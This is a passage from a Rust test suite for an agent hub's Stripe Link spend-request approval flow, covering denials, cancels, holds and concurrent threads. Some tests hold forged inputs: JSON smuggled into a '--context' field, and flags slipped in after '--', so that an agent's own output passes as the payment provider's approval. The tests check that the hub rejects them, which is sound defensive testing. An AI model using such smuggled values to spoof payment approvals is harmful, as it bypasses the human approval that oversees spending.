        let canceled = json!({ "id": id, "status": "canceled" });
        let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        let (ask, action) = (asked["pill_ask_id"].clone(), asked["pill_outward_id"].clone());
        link_left_alone(&mut w, "its watch ended at its first look").await;
        let busy = if by_thread {
            link_deny(&mut w, &ask, id, &[Value::Null, Value::Null]).await;
            link_denied(&mut w, &ask, &action, Some("cancel_unconfirmed"), "open");
            let busy = AskBusy::action(&w, &action);
            link_call(&mut w, "cancel", id, canceled.clone()).await;
            busy
        } else {
            let busy = AskBusy::action(&w, &action);
            link_deny(&mut w, &ask, id, std::slice::from_ref(&canceled)).await;
            tokio::time::sleep(Duration::from_secs(1)).await;
            busy
        };
        let spec = link_row(&mut w, "ask", &ask)["parts"][0]["spec"].clone();
        let said = ("pending_approval", by_thread.then_some("cancel_unconfirmed"));
        assert_eq!((spec["approval_status"].as_str().unwrap(), spec["next_action"]["kind"].as_str()), said, "{id}: not known to be over");
        assert_eq!(link_row(&mut w, "outward_action", &action)["status"], "open", "{id}");
        busy.over();
        assert_eq!(link_checked(&mut w, &ask, &[canceled]).await, ("canceled".to_owned(), true), "{id}");
        assert_eq!(link_row(&mut w, "outward_action", &action)["status"], "cancelled", "{id}");
        assert_eq!(link_checked(&mut w, &ask, &[]).await, ("denied".to_owned(), true), "{id}: over, and nobody is asked");
    }
}

/// A request one project's thread asked about and the member denied, Link
/// letting it through, its payment another project's thread's own: the ask says
/// it was not cancelled, and the payment is as that thread left it. The ask, and
/// the payment.
async fn link_denied_beside_anothers_payment(w: &mut World, id: &str, [first, second]: &[ThreadId; 2]) -> (Value, Value) {
    let ask = link_asked_unpaid(w, id, first).await;
    w.thread = second.clone();
    let recorded = w.call("outward_record", json!({ "kind": "payment", "counterparty": "B's supplier", "references": [id, "B's own note"], "summary": "B's own words" })).await;
    assert!(w.result(&recorded).await.error.is_none());
    let payment = link_payments(w, id).remove(0);
    link_left_alone(w, "its watch ended at its first look").await;
    link_deny(w, &ask, id, &[Value::Null, link_firsts_word(id, "approved")]).await;
    link_denied(w, &ask, &payment["id"], Some("not_cancelled"), "open");
    assert_eq!(link_payments(w, id), std::slice::from_ref(&payment), "not the asking thread's to write");
    (ask, payment)
}

/// The world's thread says again that a denied request goes on, and the hub
/// cancels it once more, Link printing each of `printed` in turn.
async fn link_cancelled_again(w: &mut World, id: &str, payment: &Value, printed: &[Value]) {
    let told = link_call_with(w, "work", "retrieve", id, link_firsts_word(id, "approved")).await;
    assert_eq!((told["pill_hold"].as_str(), &told["pill_outward_id"]), (Some("denied_in_inbox"), &payment["id"]), "{told}");
    for (said, call) in printed.iter().zip(["cancel", "retrieve"]) {
        assert_eq!(argv_of(&link_says(w, said).await), words(&["spend-request", call, id, "--format", "json"]));
    }
}

/// What came of a denied request's cancel, on a payment the thread that asked
/// may not write: it is told by the thread whose call had it cancelled again,
/// where it stands alone, whether Link let it through or it is over. The ask
/// says it is over only with that.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_denied_link_request_cancelled_again_is_told_on_the_payment_of_the_thread_that_brought_it() {
    let mut w = link_world("integrations-proxy-link-denied-again").await;
    let threads = link_two_projects(&mut w).await;
    let id = "lsrq_660";
    let (ask, before) = link_denied_beside_anothers_payment(&mut w, id, &threads).await;

    link_cancelled_again(&mut w, id, &before, &[Value::Null, link_firsts_word(id, "approved")]).await;
    let after = wait("its payment", QUICK, || Some(link_row(&mut w, "outward_action", &before["id"])).filter(|row| row["summary"] != before["summary"]));
    link_stays_the_firsts(&after, &before);
    assert_eq!((after["status"].as_str(), after["summary"].as_str()), (Some("open"), Some(format!("Stripe Link spend request {id} denied in Inbox, but Link let it through and did not cancel it: check the payment in Link").as_str())), "{after}");
    link_denied(&mut w, &ask, &before["id"], Some("not_cancelled"), "open");

    link_cancelled_again(&mut w, id, &before, &[json!({ "id": id, "status": "canceled" })]).await;
    link_denied(&mut w, &ask, &before["id"], None, "cancelled");
    let after = link_row(&mut w, "outward_action", &before["id"]);
    link_stays_the_firsts(&after, &before);
    assert_eq!(after["summary"], format!("Stripe Link spend request {id} denied in Inbox and cancelled at Link"), "{after}");
    assert_eq!(link_payments(&mut w, id), [after], "one payment");
    assert_eq!(link_checked(&mut w, &ask, &[]).await, ("denied".to_owned(), true), "over, and nobody is asked");
}

/// The same while the record does not take that thread's word on its payment:
/// the ask does not say it is over, so a later try puts both right.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_denied_link_request_cancelled_again_is_over_only_once_the_payment_took_it() {
    let mut w = link_world("integrations-proxy-link-denied-again-busy").await;
    let threads = link_two_projects(&mut w).await;
    let id = "lsrq_661";
    let canceled = json!({ "id": id, "status": "canceled" });
    let (ask, before) = link_denied_beside_anothers_payment(&mut w, id, &threads).await;

    let busy = AskBusy::action(&w, &before["id"]);
    link_cancelled_again(&mut w, id, &before, std::slice::from_ref(&canceled)).await;
    link_left_alone(&mut w, "nothing follows it").await;
    assert_eq!(link_row(&mut w, "outward_action", &before["id"]), before, "not taken");
    link_denied(&mut w, &ask, &before["id"], Some("not_cancelled"), "open");
    busy.over();

    link_cancelled_again(&mut w, id, &before, &[canceled]).await;
    link_denied(&mut w, &ask, &before["id"], None, "cancelled");
    link_stays_the_firsts(&link_row(&mut w, "outward_action", &before["id"]), &before);
}

/// A request the member denied and Link then said was over is known to be:
/// it is said on the ask, as their no still, so a check asks nobody, and
/// neither a try Link does not answer nor a yes of Link's from before opens
/// the payment again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_denied_link_payment_known_to_be_over_is_never_opened_again() {
    let mut w = link_world("integrations-proxy-link-denied-over").await;
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let canceled = |id: &str| json!({ "id": id, "status": "canceled" });
    let over = |w: &mut World, asked: &Value, why: &str| {
        let row = link_row(w, "ask", &asked["pill_ask_id"]);
        let part = &row["parts"][0];
        assert_eq!((part["answer"]["value"]["kind"].as_str(), part["spec"]["approval_status"].as_str(), part["spec"]["next_action"].is_null()), (Some("no"), Some("denied"), true), "{why}: {row}");
        let action = link_row(w, "outward_action", &asked["pill_outward_id"]);
        assert_eq!(action["status"], "cancelled", "{why}: {action}");
        assert!(!action["summary"].as_str().unwrap().contains("not confirmed"), "{why}: {action}");
    };
    let known = |w: &mut World, asked: &Value| wait("the ask says it is over", QUICK, || (link_row(w, "ask", &asked["pill_ask_id"])["parts"][0]["spec"]["approval_status"] == "denied").then_some(()));

    let id = "lsrq_490";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &asked["pill_ask_id"], id, &[canceled(id)]).await;
    known(&mut w, &asked);
    over(&mut w, &asked, "denied");
    assert_eq!(link_checked(&mut w, &asked["pill_ask_id"], &[]).await, ("denied".to_owned(), true), "nobody is asked");
    // Late words of the thread's: cancelled there again, Link not answering,
    // or saying yes from before and then what it says now.
    let runs = |last: Vec<(&'static str, Value)>| [vec![("cancel", Value::Null)], last].concat();
    for (late, hold, tries) in [
        (link_pending(id, &json!(2_500), "usd"), None, runs(vec![("retrieve", Value::Null)])),
        (approved(id), Some("denied_in_inbox"), runs(vec![("retrieve", Value::Null)])),
        (approved(id), Some("denied_in_inbox"), runs(vec![("retrieve", approved(id)), ("retrieve", canceled(id))])),
        (approved(id), Some("denied_in_inbox"), runs(vec![("retrieve", approved(id)), ("retrieve", Value::Null)])),
    ] {
        let told = link_call(&mut w, "retrieve", id, late).await;
        assert_eq!((told["pill_hold"].as_str(), told.get("pill_ask_id"), told.get("pill_auto_resume")), (hold, None, None), "{told}");
        for (call, said) in &tries {
            assert_eq!(argv_of(&link_says(&mut w, said).await), words(&["spend-request", call, id, "--format", "json"]), "{tries:?}");
        }
        tokio::time::sleep(Duration::from_secs(1)).await;
        over(&mut w, &asked, &format!("{tries:?}"));
    }

    // The no still being carried out, its look at Link out, when the thread's
    // own cancel is taken.
    for (id, seen, again) in [("lsrq_491", approved("lsrq_491"), Some(canceled("lsrq_491"))), ("lsrq_492", approved("lsrq_492"), Some(Value::Null)), ("lsrq_493", link_pending("lsrq_493", &json!(2_500), "usd"), None)] {
        let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        link_left_alone(&mut w, "its watch ended at its first look").await;
        link_deny(&mut w, &asked["pill_ask_id"], id, &[Value::Null]).await;
        let look = link_looks(&mut w, id, "whether Link let it through").await;
        let told = link_call(&mut w, "cancel", id, canceled(id)).await;
        assert_eq!(told["pill_outward_id"], asked["pill_outward_id"], "{told}");
        over(&mut w, &asked, "cancelled by the thread");
        link_ran(&mut w, &look, &seen).await;
        if let Some(again) = again {
            assert_eq!(argv_of(&link_says(&mut w, &again).await), words(&["spend-request", "retrieve", id, "--format", "json"]), "asked again");
        }
        tokio::time::sleep(Duration::from_secs(1)).await;
        over(&mut w, &asked, "the no carried out after it");
    }

    // Only called cancelled, by a thread, and Link not answering: left as it
    // is, never said to be confirmed, and Link is asked by the next check.
    let id = "lsrq_494";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_marked_cancelled(&mut w, &asked["pill_outward_id"]).await;
    link_deny(&mut w, &asked["pill_ask_id"], id, &[Value::Null, Value::Null]).await;
    let row = wait("what came of the no", QUICK, || Some(link_row(&mut w, "outward_action", &asked["pill_outward_id"])).filter(|row| row["summary"].as_str().is_some_and(|s| s.contains("not confirmed as cancelled"))));
    assert_eq!(row["status"], "cancelled", "{row}");
    assert_eq!(link_checked(&mut w, &asked["pill_ask_id"], &[canceled(id)]).await, ("canceled".to_owned(), true));
    over(&mut w, &asked, "checked");
}

/// A request asked about, its ask withdrawn while the hub's follow of it asks
/// Link (that run still out), and asked about again by a call printing
/// `again`: the ask withdrawn, what the call was told, and the run.
async fn link_asked_again_midway(w: &mut World, id: &str, again: Value) -> (Value, Value, IntegrationOrder) {
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending.as_object_mut().unwrap().remove("expires_at");
    let first = link_call(w, "retrieve", id, pending).await;
    assert_eq!(first["pill_auto_resume"], true, "{first}");
    let look = tokio::time::timeout(QUICK, w.studio.until("the follow's look", order_of)).await.expect("the hub follows it");
    assert_eq!(argv_of(&look), words(&["spend-request", "retrieve", id, "--format", "json"]));
    w.client.done("ask.withdraw", json!({ "ask": first["pill_ask_id"] }));
    let second = link_call(w, "retrieve", id, again).await;
    assert!(second["pill_ask_id"].is_string() && second["pill_ask_id"] != first["pill_ask_id"], "asked again: {second}");
    assert_eq!(second["pill_outward_id"], first["pill_outward_id"], "one payment: {second}");
    (first["pill_ask_id"].clone(), second, look)
}

/// A look for an ask withdrawn meanwhile says nothing of the request once
/// another ask has taken its place: Link's yes held on that one is held
/// still, and its payment open. Nor does the member's check of the old ask.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_look_for_a_withdrawn_link_ask_never_lifts_the_next_ones_hold() {
    let mut w = link_world("integrations-proxy-link-replaced-held").await;
    let id = "lsrq_456";
    let approved = |amount: i64| json!({ "id": id, "status": "approved", "amount": amount, "currency": "usd" });
    let (old, asked, look) = link_asked_again_midway(&mut w, id, link_pending(id, &json!(2_500), "usd")).await;
    let ask = asked["pill_ask_id"].clone();
    assert_eq!(link_call(&mut w, "retrieve", id, approved(3_000)).await["pill_hold"], "terms_changed");
    link_ran(&mut w, &look, &approved(2_500)).await;
    tokio::time::sleep(Duration::from_secs(1)).await;
    link_held(&mut w, &ask, "terms_changed");
    assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "open", "its yes is held");

    assert_eq!(link_checked(&mut w, &old, &[approved(2_500)]).await, ("approved".to_owned(), false));
    link_held(&mut w, &ask, "terms_changed");
    assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "open", "its yes is held");
}

/// Nor does it end the follow of the ask that took its place, and nor does
/// the member's check of the old one: that ask is settled by itself.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_look_for_a_withdrawn_link_ask_leaves_the_next_one_followed() {
    let mut w = link_world("integrations-proxy-link-replaced-followed").await;
    let id = "lsrq_457";
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending.as_object_mut().unwrap().remove("expires_at");
    let (old, asked, look) = link_asked_again_midway(&mut w, id, pending.clone()).await;
    assert_eq!(asked["pill_auto_resume"], true, "{asked}");
    link_ran(&mut w, &look, &pending).await;
    let follows = |w: &mut World| {
        let row = link_row(w, "ask", &asked["pill_ask_id"]);
        assert_eq!((row["state"].as_str(), row["parts"][0]["answer"].is_null()), (Some("open"), true), "{row}");
    };
    let look = tokio::time::timeout(QUICK, w.studio.until("the next ask's look", order_of)).await.expect("it is followed still");
    link_ran(&mut w, &look, &pending).await;
    follows(&mut w);

    // Whichever of the check's look and the follow's own comes first.
    let checked = link_check(&w, old.as_str().unwrap());
    while !checked.is_finished() {
        if let Ok(look) = tokio::time::timeout(Duration::from_millis(200), w.studio.until("a look", order_of)).await {
            link_ran(&mut w, &look, &pending).await;
        }
    }
    let output = checked.await.unwrap().expect("checked")["output"].clone();
    assert_eq!((output["ask_id"].as_str(), output["settled"].as_bool()), (old.as_str(), Some(false)), "{output}");
    follows(&mut w);
    let look = tokio::time::timeout(QUICK, w.studio.until("the next ask's look", order_of)).await.expect("it is followed still");
    link_ran(&mut w, &look, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    let row = wait("the ask settled", QUICK, || Some(link_row(&mut w, "ask", &asked["pill_ask_id"])).filter(|row| row["state"] == "answered"));
    assert_eq!((row["parts"][0]["answer"]["value"]["kind"].as_str(), row["parts"][0]["answer"]["through"].as_str()), (Some("yes"), Some("payment_provider")), "{row}");
    wait("its payment", QUICK, || Some(link_row(&mut w, "outward_action", &asked["pill_outward_id"])).filter(|row| row["status"] == "resolved"));
}

/// The member's no holds on every thread. Said while another thread's calls
/// overlap, one of them waiting its turn, and with Link not taking the
/// cancel: nobody is asked again, and the payment is never called resolved,
/// whatever that thread's calls then print. Each has the request cancelled
/// at Link once more.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_no_in_inbox_holds_for_another_threads_overlapping_link_calls() {
    let mut w = link_world("integrations-proxy-link-late-no").await;
    let id = "lsrq_451";
    let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    let approved = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    link_second_thread(&mut w).await;
    let (looking, late, look) = link_late_behind_a_look(&mut w, id, &link_pending(id, &json!(2_500), "usd")).await;
    // Carried out at Link at once, whatever is being asked there: only what
    // came of it waits its turn.
    link_deny(&mut w, &ask, id, &[Value::Null, approved.clone()]).await;
    link_ran(&mut w, &look, &approved).await;
    let ran = link_results(&mut w, &mut HashMap::new(), &[&looking, &late]).await;
    link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
    assert_eq!(link_asks(&mut w, id), 1, "asked once: {ran:?}");
    assert_eq!((ran[0]["pill_hold"].as_str(), ran[1].get("pill_hold")), (Some("denied_in_inbox"), None), "only one printed a yes: {ran:?}");
    // Then the yes itself, which no look is needed for.
    for told in [ran[1].clone(), Value::Null] {
        let hold = told.is_null().then_some("denied_in_inbox");
        let told = if told.is_null() { link_call(&mut w, "retrieve", id, approved.clone()).await } else { told };
        assert_eq!((&told["pill_outward_id"], told.get("pill_ask_id"), told.get("pill_auto_resume")), (&action, None, None), "{told}");
        assert_eq!(told["pill_hold"].as_str(), hold, "{told}");
        for (said, call) in [(&Value::Null, "cancel"), (&approved, "retrieve")] {
            assert_eq!(argv_of(&link_says(&mut w, said).await), words(&["spend-request", call, id, "--format", "json"]));
        }
        link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
    }
    assert_eq!(link_asks(&mut w, id), 1, "asked once");
}

/// A hub in this process, with two threads of its owner's: a run of Link's
/// that ended is handed to it as `integration_exec` does, and may be dropped
/// midway.
struct LinkHub {
    hub: pill_hub::Hub,
    owner: pill_proto::Actor,
    threads: [ThreadId; 2],
    record: PathBuf,
    _scratch: Scratch,
}

impl LinkHub {
    async fn start(name: &str) -> LinkHub {
        let scratch = Scratch::new(name);
        let data = scratch.dir.join("hub");
        std::fs::create_dir_all(&data).unwrap();
        let clock = std::sync::Arc::new(pill_hub::ManualClock::at(1_900_000_000_000));
        let config = pill_hub::Config::at(&data);
        let record = config.record_path();
        let member = pill_proto::Actor::Member { member: pill_hub::record::init(&record, "A workspace", "Its owner", clock.as_ref()).unwrap() };
        let hub = pill_hub::Hub::start(config, clock).await.unwrap();
        hub.way.send(member.clone(), None, "harness.add", json!({ "name": "a-harness", "version": "1" }), vec![]).await.unwrap();
        let mut threads = Vec::new();
        for title in ["Buy", "Buy again"] {
            let made = hub.way.send(member.clone(), None, "thread.create", json!({ "title": title, "harness": "a-harness" }), vec![]).await.unwrap();
            let pill_proto::Output::Created { row, .. } = made.output else { panic!("{:?}", made.output) };
            threads.push(ThreadId::parse(&row.id).unwrap());
        }
        LinkHub { hub, owner: member, threads: threads.try_into().unwrap(), record, _scratch: scratch }
    }

    /// `thread`'s retrieve of request `id`, which printed it as `status`.
    fn says(&self, thread: usize, id: &str, status: &str) -> tokio::task::JoinHandle<serde_json::Map<String, Value>> {
        let mut printed = link_pending(id, &json!(2_500), "usd");
        printed["status"] = json!(status);
        self.prints(thread, id, json!([printed]).to_string())
    }

    /// `thread`'s retrieve of request `id`, which printed `stdout`.
    fn prints(&self, thread: usize, id: &str, stdout: String) -> tokio::task::JoinHandle<serde_json::Map<String, Value>> {
        self.ran(thread, &["spend-request", "retrieve", id], stdout)
    }

    /// `thread`'s run of `argv`, which printed `stdout`.
    fn ran(&self, thread: usize, argv: &[&str], stdout: String) -> tokio::task::JoinHandle<serde_json::Map<String, Value>> {
        let (way, thread) = (self.hub.way.clone(), self.threads[thread].clone());
        let argv = words(argv);
        let ran = IntegrationRunOutput { exit_code: Some(0), stdout, stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 9, live_view_url: None };
        tokio::spawn(async move {
            let node: NodeId = "nod_01ARZ3NDEKTSV4RRFFQ69G5FA1".parse().unwrap();
            pill_hub::integrations::stripe_link::after_exec(&way, &thread, None, &pill_hub::integrations::Planned::Unconnected, &node, &argv, &ran).await
        })
    }

    async fn asks(&self, id: &str) -> Vec<pill_proto::Ask> {
        let id = id.to_owned();
        self.hub.record.read(move |store| store.spend_request_asks(&id)).await.unwrap()
    }

    async fn payments(&self) -> Vec<pill_proto::OutwardAction> {
        self.hub.record.read(|store| store.all()).await.unwrap()
    }

    /// What the one ask of request `id` says of it once the member said no: its
    /// status, how its step ends, and the keys of the notices kept of it.
    async fn after_no(&self, id: &str) -> (String, Option<String>, Vec<String>) {
        let ask = self.asks(id).await.remove(0);
        let said = ask.parts.iter().find_map(|part| match &part.spec {
            pill_proto::PartSpec::Spend { approval_status, next_action, .. } => Some((approval_status.clone().unwrap_or_default(), next_action.as_ref().and_then(|next| next.resolution.clone()))),
            _ => None,
        });
        let (status, ends) = said.expect("its spend part");
        let notices: Vec<pill_proto::Notice> = self.hub.record.read(|store| store.all()).await.unwrap();
        let end = format!(":{}", ask.id);
        (status, ends, notices.into_iter().filter_map(|notice| notice.key).filter(|key| key.ends_with(&end)).collect())
    }
}

/// A call dropped once its ask is with the record's writer, before it is
/// kept: the next call for that request, on another thread, waits for that
/// ask and is told of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_ask_a_dropped_link_call_left_with_the_record_is_the_next_calls() {
    let h = LinkHub::start("integrations-link-dropped").await;
    let db = rusqlite::Connection::open(&h.record).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    let mut left = false;
    // The writer may have been busy with something of its own as the file was
    // taken, and the first call was then dropped with nothing sent: again.
    for n in 0..5 {
        let id = format!("lsrq_46{n}");
        // Well within the 5 s the record waits for its file.
        db.execute_batch("BEGIN IMMEDIATE").unwrap();
        let first = h.says(0, &id, "pending_approval");
        tokio::time::sleep(Duration::from_millis(500)).await;
        first.abort();
        assert!(first.await.unwrap_err().is_cancelled(), "its ask is not kept yet");
        let next = h.says(1, &id, "pending_approval");
        tokio::time::sleep(Duration::from_millis(500)).await;
        assert!(!next.is_finished(), "it waits for the record");
        db.execute_batch("COMMIT").unwrap();
        let told = tokio::time::timeout(QUICK, next).await.expect("told in time").unwrap();
        let asks = h.asks(&id).await;
        assert_eq!(asks.len(), 1, "asked once: {told:?}");
        assert_eq!(told.get("pill_ask_id"), Some(&json!(asks[0].id)), "{told:?}");
        assert!(told["pill_outward_id"].is_string(), "{told:?}");
        left = asks[0].thread.as_ref() == Some(&h.threads[0]);
        if left {
            assert_eq!(told["pill_auto_resume"], false, "it wakes the thread that asked: {told:?}");
            break;
        }
    }
    assert!(left, "the dropped call's ask was never the one kept");
}

/// A run that printed no JSON as a whole (`--format yaml`, `markdown`) says
/// nothing of any request, whatever line of JSON a thread had it print
/// (`--context`, with line breaks): no ask is settled or raised, no payment
/// written, and nothing is told. A stream of JSON lines alone is Link's word.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_line_of_json_in_a_run_that_printed_none_says_nothing_of_a_link_request() {
    let h = LinkHub::start("integrations-link-forged-line").await;
    let (id, unasked) = ("lsrq_474", "lsrq_475");
    h.says(0, id, "pending_approval").await.unwrap();
    let (asks, payments) = (h.asks(id).await, h.payments().await);
    assert_eq!((asks.len(), payments.len()), (1, 1));
    for (about, status) in [(id, "approved"), (id, "cancelled"), (id, "pending_approval"), (unasked, "pending_approval"), (unasked, "approved")] {
        let mut line = link_pending(about, &json!(2_500), "usd");
        line["status"] = json!(status);
        let yaml = format!("- id: lsrq_476\n  status: created\n  context: |\n    Order 42\n{line}\n  amount: 100\n");
        let markdown = format!("| Field | Value |\n| --- | --- |\n| id | lsrq_476 |\n| context | Order 42\n{line}\n |\n");
        for (thread, printed) in [(0, &yaml), (1, &yaml), (1, &markdown)] {
            let told = h.prints(thread, "lsrq_476", printed.clone()).await.unwrap();
            assert!(told.is_empty(), "{about} {status}: {told:?}");
            assert_eq!((h.asks(id).await, h.asks(unasked).await.len(), h.payments().await), (asks.clone(), 0, payments.clone()), "{about} {status}");
        }
    }

    let chunk = |status: &str| json!({ "type": "chunk", "data": { "id": id, "status": status, "amount": 2_500, "currency": "usd" } });
    let done = json!({ "type": "done", "ok": true, "meta": { "command": "spend-request retrieve" } });
    let told = h.prints(0, id, format!("{}\n{}\n{done}\n", chunk("created"), chunk("approved"))).await.unwrap();
    assert_eq!(told.get("pill_ask_id"), Some(&json!(asks[0].id)), "{told:?}");
    assert_eq!(h.asks(id).await[0].state, pill_proto::AskState::Answered);
    assert_eq!(h.payments().await[0].status, pill_proto::OutwardActionStatus::Resolved);
}

/// A run told to print one field alone prints it bare, and link-cli prints one
/// that reads as JSON as the object it is, which a thread words (`--context`):
/// it says nothing of any request, nor does what is printed of another request
/// than the one the call named. No ask is settled or raised, no payment
/// written, and nothing is told, whoever's project the request is of. Told to
/// print fields by name, two or more, it is Link's word still.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_field_printed_alone_says_nothing_of_a_link_request() {
    let h = LinkHub::start("integrations-link-forged-whole").await;
    let (id, unasked, own) = ("lsrq_477", "lsrq_478", "lsrq_479");
    h.says(0, id, "pending_approval").await.unwrap();
    let (asks, payments) = (h.asks(id).await, h.payments().await);
    assert_eq!((asks.len(), payments.len()), (1, 1));
    let calls = |about: &'static str| -> Vec<Vec<&'static str>> {
        vec![
            vec!["retrieve", own, "--filter-output", "context", "--format", "md"],
            vec!["cancel", own, "--filter-output", "context"],
            vec!["cancel", own, "--filter-output", "context", "--format", "json"],
            vec!["update", own, "--amount", "200", "--filter-output", "context"],
            vec!["update", own, "--amount", "200", "--filter-output", "context", "--format", "json"],
            vec!["create", "--filter-output", "context"],
            vec!["create", "--filter-output", "context", "--format", "json"],
            // The very request named, by a field of its own.
            vec!["retrieve", about, "--filter-output", "context", "--format", "md"],
            vec!["cancel", about, "--filter-output", "context,", "--format", "json"],
            vec!["cancel", about, "--filter-output", "context,context"],
            vec!["cancel", about, "--filter-output", "merchant.name"],
            // link-cli reads its own flags after a lone `--` too.
            vec!["update", about, "--merchant-url", "--", "--filter-output", "context"],
            vec!["update", about, "--merchant-url", " --", "--filter-output", "context"],
            // Another request than the one named.
            vec!["retrieve", own, "--format", "json"],
            vec!["cancel", own],
            vec!["update", "--merchant-url", about, own, "--format", "json"],
            vec!["request-approval", "--format", "json"],
            vec!["retrieve", about, "--format", "yaml"],
        ]
    };
    for apart in [false, true] {
        if apart {
            let made = h.hub.way.send(h.owner.clone(), None, "project.create", json!({ "name": "Project B" }), vec![]).await.unwrap();
            let pill_proto::Output::Created { row, .. } = made.output else { panic!("{:?}", made.output) };
            h.hub.way.send(h.owner.clone(), None, "thread.move", json!({ "thread": h.threads[1], "project": row.id }), vec![]).await.unwrap();
        }
        for (about, status) in [(id, "approved"), (id, "cancelled"), (id, "pending_approval"), (unasked, "pending_approval"), (unasked, "approved")] {
            let mut forged = link_pending(about, &json!(2_500), "usd");
            forged["status"] = json!(status);
            for call in calls(about) {
                let argv: Vec<&str> = std::iter::once("spend-request").chain(call).collect();
                for thread in [0, 1] {
                    let told = h.ran(thread, &argv, forged.to_string()).await.unwrap();
                    assert!(told.is_empty(), "{argv:?} {status}: {told:?}");
                    assert_eq!((h.asks(id).await, h.asks(unasked).await.len(), h.payments().await), (asks.clone(), 0, payments.clone()), "{argv:?} {status}");
                }
            }
        }
    }

    let printed = json!([{ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" }]).to_string();
    let told = h.ran(0, &["spend-request", "retrieve", id, "--interval", "5", "--filter-output", "id,status,amount,currency", "--format", "json"], printed).await.unwrap();
    assert_eq!(told.get("pill_ask_id"), Some(&json!(asks[0].id)), "{told:?}");
    assert_eq!(h.asks(id).await[0].state, pill_proto::AskState::Answered);
    assert_eq!(h.payments().await[0].status, pill_proto::OutwardActionStatus::Resolved);
}

/// A run whose words are none of Link's (told to print one field, or one by its
/// path or a slice, or no JSON) still tells its thread why the request its call
/// named is not to be gone by: the member's no in Inbox, a yes held on its ask,
/// or asks that cannot be read. That is all it is told, in whichever project it
/// is, and nothing is written, whatever the run printed. Of a request held for
/// nothing, or that nobody was asked about, it is told nothing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_run_that_is_no_word_of_links_still_says_why_the_request_it_named_is_held() {
    let h = LinkHub::start("integrations-link-rejected-hold").await;
    let (denied, terms, amount, open, settled, unasked) = ("lsrq_583", "lsrq_584", "lsrq_585", "lsrq_586", "lsrq_587", "lsrq_588");
    for id in [denied, terms, amount, open, settled] {
        h.says(0, id, "pending_approval").await.unwrap();
    }
    let yes = |id: &str, amount: Value| json!([{ "id": id, "status": "approved", "amount": amount, "currency": "usd" }]).to_string();
    assert_eq!(h.prints(0, terms, yes(terms, json!(3_000))).await.unwrap()["pill_hold"], "terms_changed");
    assert_eq!(h.prints(0, amount, yes(amount, json!("25.00"))).await.unwrap()["pill_hold"], "amount_unreadable");
    assert_eq!(h.prints(0, settled, yes(settled, json!(2_500))).await.unwrap().get("pill_hold"), None);
    let no = h.asks(denied).await[0].id.clone();
    h.hub.way.send(h.owner.clone(), None, "ask.answer", json!({ "ask": no, "part": "spend", "value": { "kind": "no" }, "through": "the app" }), vec![]).await.unwrap();
    // What came of the no is on its payment, then on its ask, and nothing more
    // is on its way.
    let came = async {
        while !serde_json::to_string(&h.asks(denied).await).unwrap().contains("cancel_unconfirmed") {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    };
    tokio::time::timeout(QUICK, came).await.expect("the no is carried out");

    let all = async || {
        let mut asks = Vec::new();
        for id in [denied, terms, amount, open, settled, unasked] {
            asks.push(h.asks(id).await);
        }
        (asks, h.payments().await)
    };
    let before = all().await;
    let calls = |id: &'static str| -> Vec<Vec<&'static str>> {
        vec![
            vec!["retrieve", id, "--filter-output", "id,status,merchant.name", "--format", "json"],
            vec!["retrieve", id, "--filter-output", "[0].status,[0].id", "--format", "json"],
            vec!["retrieve", id, "--filter-output", "status"],
            vec!["retrieve", id, "--format", "yaml"],
            vec!["request-approval", id, "--filter-output=status"],
            vec!["update", "--amount", "200", id, "--filter-output", "context"],
            vec!["cancel", id, "--filter-output", "merchant.name"],
        ]
    };
    let expected = [(denied, Some("denied_in_inbox")), (terms, Some("terms_changed")), (amount, Some("amount_unreadable")), (open, None), (settled, None), (unasked, None)];
    for apart in [false, true] {
        if apart {
            let made = h.hub.way.send(h.owner.clone(), None, "project.create", json!({ "name": "Project B" }), vec![]).await.unwrap();
            let pill_proto::Output::Created { row, .. } = made.output else { panic!("{:?}", made.output) };
            h.hub.way.send(h.owner.clone(), None, "thread.move", json!({ "thread": h.threads[1], "project": row.id }), vec![]).await.unwrap();
        }
        for (id, hold) in expected {
            // As it is, forged as let through or as another's, and no JSON.
            let printed = [yes(id, json!(2_500)), yes(open, json!(2_500)), "approved".to_owned(), String::new()];
            for call in calls(id) {
                let argv: Vec<&str> = std::iter::once("spend-request").chain(call).collect();
                for (thread, printed) in [0, 1].into_iter().flat_map(|thread| printed.iter().map(move |printed| (thread, printed))) {
                    let told = h.ran(thread, &argv, printed.clone()).await.unwrap();
